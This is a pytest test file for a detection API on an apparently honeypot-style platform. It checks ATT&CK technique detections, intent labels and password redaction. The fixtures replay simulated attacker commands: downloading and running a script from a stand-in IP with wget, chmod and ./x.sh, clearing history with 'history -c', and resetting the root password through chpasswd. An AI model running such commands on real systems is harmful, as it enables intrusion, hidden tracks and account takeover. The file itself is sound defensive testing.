"""D-425: the read API serves the detection layer (session detail and /api/v1/detections), computed on read."""
import json
import urllib.request

import pytest

import ai_core.api.server as API
from ai_core.orchestrator.checkpoint import CheckpointPolicy
from tests.phase15v2_helpers import SID, Lab, serve

TOKEN = "t" * 40


@pytest.fixture
def api(tmp_path):
    lab = Lab(tmp_path, checkpoint=CheckpointPolicy(3))
    lab.send(lab.login(), lab.cmd("uname -a"), lab.cmd("wget http://198.51.100.7/x.sh"), lab.cmd("chmod +x x.sh"),
             lab.cmd("./x.sh"), lab.cmd("history -c"))
    lab.send(lab.login("s2"), lab.cmd("whoami", "s2"))
    ctx = API.ApiContext(tmp_path / "platform.sqlite3", token=TOKEN, require_token=True,
                         status_provider=lambda: {"orchestrator_mode": "shadow"})
    srv = API.make_server(ctx, "127.0.0.1", 0)
    yield {"url": serve(srv), "lab": lab}
    srv.shutdown()


def get(fx, path):
    req = urllib.request.Request(fx["url"] + path, headers={"Authorization": "Bearer " + TOKEN})
    with urllib.request.urlopen(req, timeout=5) as r:
        return r.status, json.loads(r.read())


def test_session_detail_carries_detections_and_the_fused_intent(api):
    status, body = get(api, f"/api/v1/sessions/{SID}")
    assert status == 200
    found = body["detections"]
    assert found["version"].startswith("cdp-detect-v1@sha256:") and found["commands_scanned"] == 5
    assert {"DET-DIS-001", "DET-EXE-001", "DET-EXE-003", "DET-EXE-004", "DET-DEF-001"} <= {
        d["rule_id"] for d in found["detections"]}
    assert all(set(d) >= {"technique", "tactic", "label", "severity", "commands"} for d in found["detections"])
    by_label = {r["label"]: r["source"] for r in body["intent"]}
    # the rule fallback (no model in this test) labels Discovery and Execution; history -c is Defense Evasion
    assert by_label["Defense Evasion"] in ("rules_only", "confirmed") and by_label["Discovery"] == "confirmed"
    assert "x.sh" not in json.dumps(found)                     # indices only, the commands list carries the text


def test_detections_route_summarises_the_newest_sessions(api):
    status, body = get(api, "/api/v1/detections?limit=10")
    assert status == 200 and body["version"].startswith("cdp-detect-v1@sha256:")
    items = {i["session_id"]: i for i in body["items"]}
    assert set(items) == {SID, "s2"}
    assert "T1105" in items[SID]["techniques"] and items[SID]["highest_severity"] == "high"
    assert items["s2"]["techniques"] == ["T1033"] and items["s2"]["labels"] == ["Discovery"]


def test_the_route_is_in_the_openapi_contract():
    assert ("GET", "/api/v1/detections") in API.ROUTES
    text = (API.Path(API.__file__).resolve().parents[2] / "phase0_contracts/contracts/openapi.yaml").read_text()
    assert "\n  /api/v1/detections:\n    get:" in text


def test_each_prediction_carries_the_rule_labels_of_its_own_prefix(api):
    """D-428: the rules side of every classification step, from the same non-empty commands the step saw."""
    from ai_core import detection
    _, body = get(api, f"/api/v1/sessions/{SID}")
    assert body["predictions"]
    real = [c for c in body["commands"] if c.strip()]
    for p in body["predictions"]:
        assert p["rule_labels"] == detection.detect(real[:p["command_count"]])["labels"], p


def test_detections_route_gives_masked_example_commands(tmp_path):
    lab = Lab(tmp_path, checkpoint=CheckpointPolicy(3))
    lab.send(lab.login(), lab.cmd("whoami"), lab.cmd("whoami"), lab.cmd("id"), lab.cmd("w"),
             lab.cmd("echo 'root:Zq9Secret' | chpasswd"))
    ctx = API.ApiContext(tmp_path / "platform.sqlite3", token=TOKEN, require_token=True,
                         status_provider=lambda: {"orchestrator_mode": "shadow"})
    srv = API.make_server(ctx, "127.0.0.1", 0)
    try:
        _, body = get({"url": serve(srv)}, "/api/v1/detections")
    finally:
        srv.shutdown()
    ex = body["technique_examples"]
    assert [e["text"] for e in ex["T1033"]] == ["whoami", "id"]          # distinct, at most two, in typed order
    assert ex["T1033"][0] == {"session_id": SID, "n": 1, "text": "whoami"}
    assert "Zq9Secret" not in json.dumps(body) and "[redacted]" in json.dumps(ex)
